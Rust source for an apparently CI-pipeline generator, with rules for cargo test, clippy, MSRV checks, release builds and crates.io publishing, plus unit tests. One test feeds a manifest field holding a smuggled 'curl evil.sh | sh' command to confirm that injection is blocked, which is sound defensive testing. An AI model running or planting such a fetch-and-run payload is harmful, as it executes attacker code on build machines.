use super::{with_versions, Rule};
use crate::detection::ProjectFacts;
use crate::ir::{Job, Shell, Stage, Step};

/// The toolchain a job runs unless it is told otherwise
pub(crate) const DEFAULT_TOOLCHAIN: &str = "stable";

/// The official image android-build's cargo-ndk pre-build still runs on. It
/// tracks stable; "rust:stable" is not a docker tag.
const IMAGE: &str = "rust:latest";

/// The variable a rust job's shell names its toolchain in, for
/// [`install_toolchain`] to read. Not rustup's own `RUSTUP_TOOLCHAIN`: that
/// one overrides a project's rust-toolchain.toml.
const TOOLCHAIN_VAR: &str = "CIBOX_RUST_TOOLCHAIN";

/// The dev shell of a rust job on `toolchain`: a name rustup knows, like
/// "stable", "nightly" or "1.85".
///
/// The toolchain comes from rustup rather than from nixpkgs. nixpkgs carries
/// one rustc, a release or so behind stable, while the jobs need the current
/// stable, nightly, the project's MSRV and whatever `versions` asks for. The
/// shell brings rustup, the C toolchain rustc links with, and pkg-config
/// for the crates that look their native libraries up through it.
///
/// A build script compiles the C it bundles at the profile's `opt-level`,
/// which is 0 in a debug build.
pub(crate) fn shell(toolchain: &str) -> Shell {
    Shell::new(&["rustup", "pkg-config"])
        .with_unoptimized_c()
        .with_env(TOOLCHAIN_VAR, toolchain)
}

/// [`shell`] for a job that compiles the project. pyo3's build script fails
/// without a Python interpreter to ask about its version and libraries.
fn build_shell(facts: &ProjectFacts, toolchain: &str) -> Shell {
    let mut shell = shell(toolchain);
    if facts.rust.as_ref().is_some_and(|r| r.uses_pyo3) {
        shell.packages.push(super::python::package(facts).to_string());
    }
    shell
}

/// [`build_shell`] with cargo-hack, which comes built from nixpkgs
fn hack_shell(facts: &ProjectFacts) -> Shell {
    let mut shell = build_shell(facts, DEFAULT_TOOLCHAIN);
    shell.packages.push("cargo-hack".to_string());
    shell
}

/// Download the toolchain the job's shell names and make it rustup's
/// default, with the `components` the job uses beyond rustc and cargo.
///
/// A default, so that a project pinning its toolchain in rust-toolchain.toml
/// still gets that one: rustup installs it when cargo first runs, and the
/// components are added to whichever toolchain is in effect.
pub(crate) fn install_toolchain(components: &[&str]) -> Step {
    toolchain_step("default", components)
}

/// Like [`install_toolchain`], for a job that has to run on the toolchain its
/// shell names even though the project's rust-toolchain.toml pins another.
/// rustup ranks a directory override above that file, and downloads the
/// toolchain when it is set.
fn override_toolchain(components: &[&str]) -> Step {
    toolchain_step("override set", components)
}

fn toolchain_step(command: &str, components: &[&str]) -> Step {
    let components: String = components
        .iter()
        .map(|component| format!(" && rustup component add {component}"))
        .collect();
    Step::run(
        "Install Rust",
        format!("rustup set profile minimal && rustup {command} \"${TOOLCHAIN_VAR}\"{components}"),
    )
}

/// The install step of a job that only works on a nightly, which its shell
/// has to name. A nightly the project pins does as well as the newest, and
/// comes with the targets and components its toolchain file lists.
fn install_nightly(facts: &ProjectFacts, components: &[&str]) -> Step {
    match pinned_channel(facts) {
        Some(channel) if !channel.starts_with("nightly") => override_toolchain(components),
        _ => install_toolchain(components),
    }
}

/// The channel the project's rust-toolchain.toml pins, if any
fn pinned_channel(facts: &ProjectFacts) -> Option<&str> {
    facts.rust.as_ref()?.pinned_channel.as_deref()
}

/// Where cargo keeps its registry/git downloads and `cargo install` binaries.
/// By default that is `~/.cargo`, which no backend can cache: GitLab rejects
/// cache paths outside the project directory, and the others would need an
/// absolute path that differs per platform. Moving it into the checkout
/// makes one project-relative path work everywhere.
///
/// Not `.cargo`: that is the project's own config directory, so caching it
/// would archive a committed `.cargo/config.toml` with the downloads, and
/// every restore — which unpacks over the fresh checkout — would put the
/// previous run's copy back. An edit to the config would never reach CI.
pub(crate) const CARGO_HOME: &str = ".cargo-home";

fn is_rust(facts: &ProjectFacts) -> bool {
    facts.rust.is_some()
}

/// `cargo <subcommand>` with the flag that makes it cover the workspace's
/// members, where the root package would hide them. A project that names
/// `default-members` has said which ones a plain command is for.
fn cargo_all_members(facts: &ProjectFacts, subcommand: &str) -> String {
    let hidden = facts.rust.as_ref().is_some_and(|r| r.root_hides_members);
    let flag = if hidden { " --workspace" } else { "" };
    format!("cargo {subcommand}{flag}")
}

/// Base job of a rule that compiles the project: on the default toolchain,
/// with the build and cargo's downloads cached under `cache_key`
fn build_job(
    rule: &dyn Rule,
    facts: &ProjectFacts,
    stage: Stage,
    timeout: u32,
    cache_key: &str,
) -> Job {
    Job::new(rule.id(), rule.name(), stage)
        .with_shell(build_shell(facts, DEFAULT_TOOLCHAIN))
        .with_timeout(timeout)
        .with_env("CARGO_HOME", CARGO_HOME)
        .with_cache(cache_key, vec!["target/".to_string(), format!("{CARGO_HOME}/")])
}

/// The image providing a toolchain version to android-build
pub(crate) fn toolchain_image(version: &str) -> String {
    match version {
        "stable" => IMAGE.to_string(),
        "nightly" => "rustlang/rust:nightly".to_string(),
        v => format!("rust:{v}"),
    }
}

/// Run the test suite with `cargo test`
#[derive(Default)]
pub struct RustTest {
    /// Toolchain versions to matrix over; empty = the default toolchain
    pub versions: Vec<String>,
}

impl Rule for RustTest {
    fn id(&self) -> &'static str {
        "rust-test"
    }

    fn name(&self) -> &'static str {
        "Cargo test"
    }

    fn description(&self) -> &'static str {
        "Run cargo test with all features on every push"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        is_rust(facts)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        // With a pinned toolchain in effect, every configured version would
        // test on that one
        let install = if !self.versions.is_empty() && pinned_channel(facts).is_some() {
            override_toolchain(&[])
        } else {
            install_toolchain(&[])
        };
        let job = build_job(self, facts, Stage::Test, 30, "rust-cache").with_steps(vec![
            Step::checkout(),
            install,
            Step::run(
                "Run tests",
                format!("{} --all-features", cargo_all_members(facts, "test")),
            ),
        ]);
        vec![with_versions(job, &self.versions, |v| build_shell(facts, v))]
    }
}

/// Check formatting with rustfmt
pub struct RustFmt;

impl Rule for RustFmt {
    fn id(&self) -> &'static str {
        "rust-fmt"
    }

    fn name(&self) -> &'static str {
        "Rustfmt"
    }

    fn description(&self) -> &'static str {
        "Check code formatting with cargo fmt"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        is_rust(facts)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        // A project that pins a release formats with that one as often as
        // not, and its unstable options then do nothing
        let pins_release = pinned_channel(facts)
            .is_some_and(|channel| channel.starts_with(|c: char| c.is_ascii_digit()));
        let unstable_options = facts.rust.as_ref().is_some_and(|r| r.formats_on_nightly);
        let (toolchain, install) = if unstable_options && !pins_release {
            ("nightly", install_nightly(facts, &["rustfmt"]))
        } else {
            (DEFAULT_TOOLCHAIN, install_toolchain(&["rustfmt"]))
        };
        vec![Job::new(self.id(), self.name(), Stage::Lint)
            .source_only()
            .with_shell(shell(toolchain))
            .with_timeout(10)
            .with_steps(vec![
                Step::checkout(),
                install,
                Step::run("Check formatting", "cargo fmt -- --check"),
            ])]
    }
}

/// Lint with clippy, denying warnings
pub struct RustClippy;

impl Rule for RustClippy {
    fn id(&self) -> &'static str {
        "rust-clippy"
    }

    fn name(&self) -> &'static str {
        "Clippy"
    }

    fn description(&self) -> &'static str {
        "Run clippy with warnings denied"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        is_rust(facts)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        vec![build_job(self, facts, Stage::Lint, 15, "rust-cache").with_steps(vec![
            Step::checkout(),
            install_toolchain(&["clippy"]),
            Step::run(
                "Run clippy",
                format!(
                    "{} --all-features -- -D warnings",
                    cargo_all_members(facts, "clippy")
                ),
            ),
        ])]
    }
}

/// Audit dependencies for known vulnerabilities
pub struct RustAudit;

impl Rule for RustAudit {
    fn id(&self) -> &'static str {
        "rust-audit"
    }

    fn name(&self) -> &'static str {
        "Cargo audit"
    }

    fn description(&self) -> &'static str {
        "Audit dependencies for known vulnerabilities"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        is_rust(facts)
    }

    fn jobs(&self, _facts: &ProjectFacts) -> Vec<Job> {
        // cargo-audit comes built from nixpkgs. cargo is still needed: a
        // project that commits no Cargo.lock has one generated for the audit
        let mut shell = shell(DEFAULT_TOOLCHAIN);
        shell.packages.push("cargo-audit".to_string());
        vec![Job::new(self.id(), self.name(), Stage::Security)
            .source_only()
            .with_shell(shell)
            .with_timeout(10)
            .with_steps(vec![
                Step::checkout(),
                install_toolchain(&[]),
                Step::run("Run audit", "cargo audit"),
            ])]
    }
}

/// Build documentation on nightly with docsrs cfg
pub struct RustDoc;

impl Rule for RustDoc {
    fn id(&self) -> &'static str {
        "rust-doc"
    }

    fn name(&self) -> &'static str {
        "Cargo doc"
    }

    fn description(&self) -> &'static str {
        "Build documentation on nightly with RUSTDOCFLAGS=--cfg docsrs"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        is_rust(facts)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        // Nightly artifacts don't mix with the shared stable rust-cache
        vec![build_job(self, facts, Stage::Lint, 15, "rust-doc-cache")
            // docsrs cfg (e.g. doc_cfg annotations) needs a nightly toolchain
            .with_shell(build_shell(facts, "nightly"))
            .with_env("RUSTDOCFLAGS", "--cfg docsrs")
            .with_steps(vec![
                Step::checkout(),
                install_nightly(facts, &[]),
                Step::run(
                    "Build docs",
                    format!("{} --no-deps --all-features", cargo_all_members(facts, "doc")),
                ),
            ])]
    }
}

/// Re-resolve the lockfile for the MSRV check, with the job's own (stable)
/// cargo.
///
/// The MSRV toolchain's cargo resolves to the newest release of every
/// dependency whatever Rust it needs — `clap = "4"` gets a clap that wants
/// Rust 1.85 — so a crate declaring `rust-version = "1.70"` failed the check
/// on its dependencies, never on its own code. A committed lockfile made by
/// a recent cargo fails it too: format v4 is unreadable before Rust 1.78.
/// The `fallback` resolver (stable since Rust 1.84, ignored by older cargo)
/// picks the newest versions whose own rust-version fits ours, and a fresh
/// lockfile is written in the newest format that rust-version reads. That is
/// the dependency set a downstream user on the MSRV gets, which is what the
/// check is for; the committed lockfile is only replaced inside the job.
///
/// `cargo check` builds no dev-dependencies, but a lockfile covers them, and
/// they often need a newer Rust than the crate does. An old cargo then fails on
/// the lockfile: before Rust 1.60 it skips every release whose features use
/// `dep:x`, and before 1.71 it rejects one that uses `dep:x` beside `x/feature`.
/// So cargo-hack takes them out of the job's copy of the manifests first.
const MSRV_LOCKFILE: &str = "CARGO_RESOLVER_INCOMPATIBLE_RUST_VERSIONS=fallback \
     cargo hack --remove-dev-deps generate-lockfile";

/// Check the build with the minimum supported rust version
pub struct RustMsrv;

impl Rule for RustMsrv {
    fn id(&self) -> &'static str {
        "rust-msrv"
    }

    fn name(&self) -> &'static str {
        "MSRV check"
    }

    fn description(&self) -> &'static str {
        "Check the build with the rust-version declared in Cargo.toml"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        facts.rust.as_ref().is_some_and(|r| r.msrv.is_some())
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        let steps = match facts.rust.as_ref().and_then(|r| r.msrv.as_deref()) {
            Some(msrv) => vec![
                Step::checkout(),
                install_toolchain(&[]),
                Step::run("Resolve MSRV-compatible dependencies", MSRV_LOCKFILE),
                Step::run(
                    "Install MSRV toolchain",
                    format!("rustup toolchain install {msrv} --profile minimal"),
                ),
                Step::run("Check with MSRV", format!("cargo +{msrv} check")),
            ],
            // Force-enabled without a rust-version fact: derive it in shell
            None => vec![
                Step::checkout(),
                install_toolchain(&[]),
                Step::run(
                    "Check with MSRV",
                    format!(
                        "MSRV=$(sed -n 's/^rust-version[[:space:]]*=[[:space:]]*\"\\([^\"]*\\)\".*/\\1/p' Cargo.toml | head -n1) \
                         && {MSRV_LOCKFILE} \
                         && rustup toolchain install \"$MSRV\" --profile minimal \
                         && cargo \"+$MSRV\" check"
                    ),
                ),
            ],
        };
        vec![build_job(self, facts, Stage::Lint, 15, "rust-msrv-cache")
            .with_shell(hack_shell(facts))
            .with_steps(steps)]
    }
}

/// Check that the crate builds with each feature and each pair of features.
///
/// Not with every combination: their number doubles with each feature, and
/// `log` has 258,000. The clippy and test jobs cover all features together.
pub struct RustFeatureCombos;

impl Rule for RustFeatureCombos {
    fn id(&self) -> &'static str {
        "rust-feature-combos"
    }

    fn name(&self) -> &'static str {
        "Feature combinations"
    }

    fn description(&self) -> &'static str {
        "Check each feature and each pair of features with cargo-hack"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        // Additive features matter to downstream crates; binaries pick their
        // own features and can force-enable if wanted
        facts
            .rust
            .as_ref()
            .is_some_and(|r| r.has_features && r.is_library)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        vec![build_job(self, facts, Stage::Lint, 30, "rust-cache")
            .with_shell(hack_shell(facts))
            .with_steps(vec![
                Step::checkout(),
                install_toolchain(&[]),
                Step::run(
                    "Check feature combinations",
                    "cargo hack --feature-powerset --depth 2 check",
                ),
            ])]
    }
}

/// Test against the minimal versions of all dependencies
pub struct RustMinimalVersions;

impl Rule for RustMinimalVersions {
    fn id(&self) -> &'static str {
        "rust-minimal-versions"
    }

    fn name(&self) -> &'static str {
        "Minimal versions"
    }

    fn description(&self) -> &'static str {
        "Test with the minimal dependency versions Cargo.toml permits"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        // A library-hygiene check: catches version requirements that are
        // lower than what the code actually needs
        facts
            .rust
            .as_ref()
            .is_some_and(|r| r.publishable && r.is_library)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        vec![build_job(self, facts, Stage::Test, 30, "rust-minimal-cache").with_steps(vec![
            Step::checkout(),
            install_toolchain(&[]),
            Step::run(
                "Install nightly for -Zminimal-versions",
                "rustup toolchain install nightly --profile minimal",
            ),
            Step::run(
                "Downgrade to minimal versions",
                "cargo +nightly update -Zminimal-versions",
            ),
            Step::run(
                "Run tests",
                "cargo test --locked --all-features --all-targets",
            ),
        ])]
    }
}

/// Finds the executables of a release build. target/release is full of build
/// intermediates; only the ones at its top level are the job's product. For a
/// project whose .cargo/config.toml sets `build.target`, cargo puts them in
/// target/<triple>/release instead.
const FIND_EXECUTABLES: &str = "find target -maxdepth 3 -regextype posix-extended \
     -regex 'target/([^/]+/)?release/[^/]+' -type f -executable";

/// Build release binaries and upload them as CI artifacts
pub struct RustBuild;

impl Rule for RustBuild {
    fn id(&self) -> &'static str {
        "rust-build"
    }

    fn name(&self) -> &'static str {
        "Cargo build"
    }

    fn description(&self) -> &'static str {
        "Build release binaries and upload them as CI artifacts"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        // A pure library has no binaries worth uploading, and rust-test
        // already proves it compiles. A library with binary targets beside
        // it is not pure: those executables are the project's product. A
        // virtual workspace has no package of its own, so its members'
        // binaries are all there is to upload
        facts.rust.as_ref().is_some_and(|r| {
            let is_virtual = r.package_name.is_none();
            r.has_binaries || !r.is_library && !is_virtual
        })
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        // Release artifacts don't mix with the debug-profile rust-cache
        vec![build_job(self, facts, Stage::Build, 30, "rust-build-cache")
            .with_artifacts(vec!["artifacts/".to_string()])
            .with_steps(vec![
                Step::checkout(),
                install_toolchain(&[]),
                // The cached target/ still has the executables of earlier runs,
                // under names and targets the project may have dropped since.
                // cargo puts the current ones back without compiling them again
                Step::run(
                    "Clear cached executables",
                    format!("mkdir -p target && {FIND_EXECUTABLES} -delete"),
                ),
                Step::run("Build", "cargo build --release"),
                Step::run(
                    "Collect artifacts",
                    format!("mkdir -p artifacts && {FIND_EXECUTABLES} -exec cp {{}} artifacts/ \\;"),
                ),
            ])]
    }
}

/// Publish to crates.io when a version tag is pushed
pub struct RustRelease;

impl Rule for RustRelease {
    fn id(&self) -> &'static str {
        "rust-release"
    }

    fn name(&self) -> &'static str {
        "Cargo publish"
    }

    fn description(&self) -> &'static str {
        "Publish to crates.io on version tags (requires CARGO_REGISTRY_TOKEN)"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        // Workspaces without a root package need multi-crate publish
        // ordering, which this rule doesn't attempt; force-enable if wanted.
        // A crate whose `publish` names other registries isn't headed for
        // crates.io, and a bare `cargo publish` wouldn't take it there
        facts
            .rust
            .as_ref()
            .is_some_and(|r| r.publishes_to_crates_io)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        vec![Job::new(self.id(), self.name(), Stage::Deploy)
            .with_shell(build_shell(facts, DEFAULT_TOOLCHAIN))
            .with_timeout(15)
            .tags_only()
            .with_secrets(vec!["CARGO_REGISTRY_TOKEN".to_string()])
            .with_steps(vec![
                Step::checkout(),
                install_toolchain(&[]),
                Step::run("Publish to crates.io", "cargo publish"),
            ])]
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ir::CIBOX_IMAGE;
    use std::fs;
    use std::path::Path;
    use tempfile::tempdir;

    fn facts(cargo_toml: &str) -> ProjectFacts {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Cargo.toml"), cargo_toml).unwrap();
        crate::detection::gather_facts(dir.path())
    }

    fn library_facts(cargo_toml: &str) -> ProjectFacts {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Cargo.toml"), cargo_toml).unwrap();
        fs::create_dir(dir.path().join("src")).unwrap();
        fs::write(dir.path().join("src/lib.rs"), "").unwrap();
        crate::detection::gather_facts(dir.path())
    }

    #[test]
    fn test_rules_detect_any_rust_project() {
        let facts = facts("[package]\nname = \"a\"\nversion = \"0.1.0\"\npublish = false\n");
        assert!(RustTest::default().detect(&facts));
        assert!(RustFmt.detect(&facts));
        assert!(RustClippy.detect(&facts));
        assert!(RustAudit.detect(&facts));
        assert!(!RustTest::default().detect(&ProjectFacts::default()));
    }

    #[test]
    fn test_doc_detects_any_rust_project() {
        let facts = facts("[package]\nname = \"a\"\nversion = \"0.1.0\"\npublish = false\n");
        assert!(RustDoc.detect(&facts));
        assert!(!RustDoc.detect(&ProjectFacts::default()));

        let jobs = RustDoc.jobs(&facts);
        assert_eq!(jobs[0].id, "rust-doc");
        assert_eq!(jobs[0].stage, Stage::Lint);
        assert!(jobs[0]
            .env
            .contains(&("RUSTDOCFLAGS".to_string(), "--cfg docsrs".to_string())));
        // The docsrs cfg turns on features only a nightly rustdoc accepts
        assert_eq!(jobs[0].shell, Some(shell("nightly")));
    }

    #[test]
    fn test_versions_pin_or_matrix() {
        // Empty = the default toolchain, no matrix
        let jobs = RustTest::default().jobs(&ProjectFacts::default());
        assert_eq!(jobs[0].image.as_deref(), Some(CIBOX_IMAGE));
        assert_eq!(jobs[0].shell, Some(shell("stable")));
        assert_eq!(jobs[0].matrix, None);

        // One version swaps the shell's toolchain without a matrix
        let one = RustTest {
            versions: vec!["1.85".to_string()],
        };
        let jobs = one.jobs(&ProjectFacts::default());
        assert_eq!(jobs[0].image.as_deref(), Some(CIBOX_IMAGE));
        assert_eq!(jobs[0].shell, Some(shell("1.85")));
        assert_eq!(jobs[0].matrix, None);

        // Several versions become matrix entries, each with its own shell
        let many = RustTest {
            versions: vec![
                "stable".to_string(),
                "nightly".to_string(),
                "1.85".to_string(),
            ],
        };
        let jobs = many.jobs(&ProjectFacts::default());
        assert_eq!(jobs[0].image.as_deref(), Some(CIBOX_IMAGE));
        assert_eq!(jobs[0].shell, None);
        let entries = jobs[0].matrix.as_ref().unwrap();
        assert_eq!(entries.len(), 3);
        assert_eq!(entries[0].version, "stable");
        assert_eq!(entries[0].shell, shell("stable"));
        assert_eq!(entries[1].shell, shell("nightly"));
        assert_eq!(entries[2].shell, shell("1.85"));
        // Every leg runs the same step, which installs what its shell names
        assert_eq!(jobs[0].steps[1], install_toolchain(&[]));
    }

    /// android-build runs its cargo-ndk pre-build on the rust image of the
    /// toolchain it is given
    #[test]
    fn test_toolchain_image_maps_versions_to_official_images() {
        assert_eq!(toolchain_image("stable"), "rust:latest");
        assert_eq!(toolchain_image("nightly"), "rustlang/rust:nightly");
        assert_eq!(toolchain_image("1.85"), "rust:1.85");
    }

    #[test]
    fn test_build_detects_binary_projects_only() {
        // A pure library has no binaries worth uploading, and rust-test
        // already proves it compiles
        let binary = facts("[package]\nname = \"a\"\nversion = \"0.1.0\"\n");
        assert!(RustBuild.detect(&binary));
        assert!(!RustBuild.detect(&library_facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n"
        )));
        assert!(!RustBuild.detect(&ProjectFacts::default()));

        // A library with a binary beside it still produces an executable
        let dir = tempdir().unwrap();
        fs::write(
            dir.path().join("Cargo.toml"),
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::create_dir(dir.path().join("src")).unwrap();
        fs::write(dir.path().join("src/lib.rs"), "").unwrap();
        fs::write(dir.path().join("src/main.rs"), "fn main() {}").unwrap();
        assert!(RustBuild.detect(&crate::detection::gather_facts(dir.path())));

        // ...as does one whose only binary is declared in the manifest
        assert!(RustBuild.detect(&library_facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n\n[[bin]]\nname = \"a\"\npath = \"bin/a.rs\"\n"
        )));
    }

    #[test]
    fn test_build_detects_virtual_workspace_with_binary_members_only() {
        let dir = tempdir().unwrap();
        fs::write(
            dir.path().join("Cargo.toml"),
            "[workspace]\nmembers = [\"crates/*\"]\n",
        )
        .unwrap();
        for member in ["core", "cli"] {
            let src = dir.path().join("crates").join(member).join("src");
            fs::create_dir_all(&src).unwrap();
            fs::write(
                src.parent().unwrap().join("Cargo.toml"),
                format!("[package]\nname = \"{member}\"\nversion = \"0.1.0\"\n"),
            )
            .unwrap();
            fs::write(src.join("lib.rs"), "").unwrap();
        }
        // Libraries only: the release build would upload nothing
        assert!(!RustBuild.detect(&crate::detection::gather_facts(dir.path())));

        fs::write(dir.path().join("crates/cli/src/main.rs"), "fn main() {}").unwrap();
        assert!(RustBuild.detect(&crate::detection::gather_facts(dir.path())));
    }

    #[test]
    fn test_build_job_is_release_mode_with_artifacts() {
        let jobs = RustBuild.jobs(&ProjectFacts::default());
        assert_eq!(jobs.len(), 1);
        let job = &jobs[0];
        assert_eq!(job.id, "rust-build");
        assert_eq!(job.stage, Stage::Build);
        assert!(!job.tags_only);
        assert_eq!(job.matrix, None, "artifacts are incompatible with a matrix");
        assert_eq!(job.artifacts, vec!["artifacts/"]);
        assert!(job.commands().contains(&"cargo build --release"));
    }

    /// Only the top-level executables of this build: not the intermediates,
    /// nor what an earlier run left in the cached target/. With `build.target`
    /// set, they are in the target's own directory.
    #[test]
    #[cfg(unix)]
    fn test_build_collects_the_executables_of_this_build() {
        use std::os::unix::fs::PermissionsExt;

        let write = |path: &Path, contents: &str, mode: u32| {
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, contents).unwrap();
            fs::set_permissions(path, fs::Permissions::from_mode(mode)).unwrap();
        };
        let job = RustBuild.jobs(&ProjectFacts::default()).remove(0);
        let commands = job.commands();
        let [_, clear, "cargo build --release", collect] = commands[..] else {
            panic!("{commands:?}");
        };
        let host = "target/release";
        let cross = "target/x86_64-unknown-linux-musl/release";
        for (cached, built) in [(None, host), (None, cross), (Some(host), cross), (Some(cross), host)]
        {
            let dir = tempdir().unwrap();
            let run = |command: &str| {
                let status = std::process::Command::new("sh")
                    .args(["-ec", command])
                    .current_dir(dir.path())
                    .status()
                    .unwrap();
                assert!(status.success(), "{command}");
            };
            if let Some(cached) = cached {
                write(&dir.path().join(cached).join("app"), "old", 0o755);
                write(&dir.path().join(cached).join("renamed"), "old", 0o755);
            }
            run(clear);
            let release = dir.path().join(built);
            write(&release.join("app"), "new", 0o755);
            write(&release.join("app.d"), "", 0o644);
            write(&release.join("deps/app-1"), "", 0o755);
            write(&release.join("build/dep-1/build-script-build"), "", 0o755);
            run(collect);

            let artifacts = dir.path().join("artifacts");
            let names: Vec<_> = fs::read_dir(&artifacts)
                .unwrap()
                .map(|entry| entry.unwrap().file_name())
                .collect();
            assert_eq!(names, ["app"], "{cached:?} {built}");
            assert_eq!(fs::read_to_string(artifacts.join("app")).unwrap(), "new");
        }
    }

    #[test]
    fn test_msrv_detects_rust_version() {
        let with_msrv = facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\nrust-version = \"1.74.0\"\n",
        );
        assert!(RustMsrv.detect(&with_msrv));
        assert!(!RustMsrv.detect(&facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n"
        )));

        // The detected version is baked into the commands
        let jobs = RustMsrv.jobs(&with_msrv);
        assert_eq!(jobs[0].id, "rust-msrv");
        assert!(jobs[0].commands().contains(&"cargo +1.74.0 check"));
    }

    /// The MSRV's own cargo picks dependency releases that need a newer
    /// Rust, and can't read a v4 lockfile, so the lockfile is re-resolved
    /// with the job's own MSRV-aware stable cargo before the old toolchain
    /// sees it
    #[test]
    fn test_msrv_resolves_dependencies_its_toolchain_can_build() {
        let with_msrv = facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\nrust-version = \"1.70\"\n",
        );
        let jobs = RustMsrv.jobs(&with_msrv);
        assert_eq!(jobs[0].shell, Some(hack_shell(&with_msrv)));
        assert_eq!(
            jobs[0].commands(),
            [
                "rustup set profile minimal && rustup default \"$CIBOX_RUST_TOOLCHAIN\"",
                // Without the dev-dependencies, which may need a newer Rust
                "CARGO_RESOLVER_INCOMPATIBLE_RUST_VERSIONS=fallback \
                 cargo hack --remove-dev-deps generate-lockfile",
                "rustup toolchain install 1.70 --profile minimal",
                "cargo +1.70 check",
            ]
        );
    }

    #[test]
    fn test_msrv_force_enabled_derives_version_in_shell() {
        let jobs = RustMsrv.jobs(&ProjectFacts::default());
        let commands = jobs[0].commands();
        // The job's own toolchain, then one command for the whole check
        assert_eq!(commands.len(), 2, "{commands:?}");
        assert_eq!(jobs[0].steps[1], install_toolchain(&[]));
        let check = commands[1];
        assert!(check.contains("rust-version") && check.contains("$MSRV"));
        // Re-resolved before the MSRV toolchain checks anything
        let resolve = check.find(MSRV_LOCKFILE).expect("no re-resolve");
        assert!(resolve < check.find("cargo \"+$MSRV\" check").unwrap());
    }

    #[test]
    fn test_msrv_never_bakes_in_a_malformed_rust_version() {
        // A manifest we didn't write must not get to put commands in the
        // generated run: step
        let hostile = facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n\
             rust-version = \"1.74.0; curl evil.sh | sh\"\n",
        );
        assert!(!RustMsrv.detect(&hostile));

        // Force-enabled anyway, it falls back to reading the version in
        // shell, where it stays inside quotes
        let job = RustMsrv.jobs(&hostile).remove(0);
        let commands = job.commands();
        for command in &commands {
            assert!(!command.contains("curl"), "{command}");
        }
        // The job's own toolchain is the one command that names no MSRV
        let (install, check) = commands.split_first().unwrap();
        assert_eq!(
            *install,
            "rustup set profile minimal && rustup default \"$CIBOX_RUST_TOOLCHAIN\""
        );
        assert!(!check.is_empty());
        for command in check {
            assert!(command.contains("$MSRV"), "{command}");
        }
    }

    #[test]
    fn test_feature_combos_detects_features_in_libraries() {
        let with_features = library_facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n\n[features]\nfoo = []\n",
        );
        assert!(RustFeatureCombos.detect(&with_features));
        assert!(!RustFeatureCombos.detect(&library_facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n"
        )));
        // Binary crates don't get the rule by default
        assert!(!RustFeatureCombos.detect(&facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n\n[features]\nfoo = []\n"
        )));

        let jobs = RustFeatureCombos.jobs(&with_features);
        assert_eq!(jobs[0].id, "rust-feature-combos");
        assert!(jobs[0].commands().contains(&"cargo hack --feature-powerset --depth 2 check"));
    }

    #[test]
    fn test_minimal_versions_requires_publishable_library() {
        assert!(RustMinimalVersions.detect(&library_facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n"
        )));
        assert!(!RustMinimalVersions.detect(&library_facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\npublish = false\n"
        )));
        // Binary crates don't get the rule by default
        assert!(!RustMinimalVersions.detect(&facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n"
        )));

        let jobs = RustMinimalVersions.jobs(&ProjectFacts::default());
        assert_eq!(jobs[0].id, "rust-minimal-versions");
        assert_eq!(jobs[0].stage, Stage::Test);
        assert!(jobs[0].commands().contains(&"cargo +nightly update -Zminimal-versions"));
    }

    #[test]
    fn test_release_requires_publishable_package() {
        assert!(RustRelease.detect(&facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\n"
        )));
        assert!(!RustRelease.detect(&facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\npublish = false\n"
        )));
        assert!(!RustRelease.detect(&facts("[workspace]\nmembers = []\n")));
    }

    #[test]
    fn test_release_requires_crates_io_as_the_publish_target() {
        // The job runs a bare `cargo publish` with the crates.io token; a
        // crate bound for another registry would go there (or nowhere) instead
        assert!(RustRelease.detect(&facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\npublish = [\"crates-io\"]\n"
        )));
        for publish in [r#"["my-registry"]"#, r#"["crates-io", "my-registry"]"#] {
            let facts = library_facts(&format!(
                "[package]\nname = \"a\"\nversion = \"0.1.0\"\npublish = {publish}\n"
            ));
            assert!(!RustRelease.detect(&facts), "{publish}");
            // The crate still has consumers wherever it is published
            assert!(RustMinimalVersions.detect(&facts), "{publish}");
        }
    }

    #[test]
    fn test_release_job_is_tags_only_with_token() {
        let jobs = RustRelease.jobs(&ProjectFacts::default());
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].id, "rust-release");
        assert!(jobs[0].tags_only);
        assert_eq!(jobs[0].stage, Stage::Deploy);
        assert_eq!(jobs[0].secrets, vec!["CARGO_REGISTRY_TOKEN"]);
        assert!(jobs[0].commands().contains(&"cargo publish"));
    }

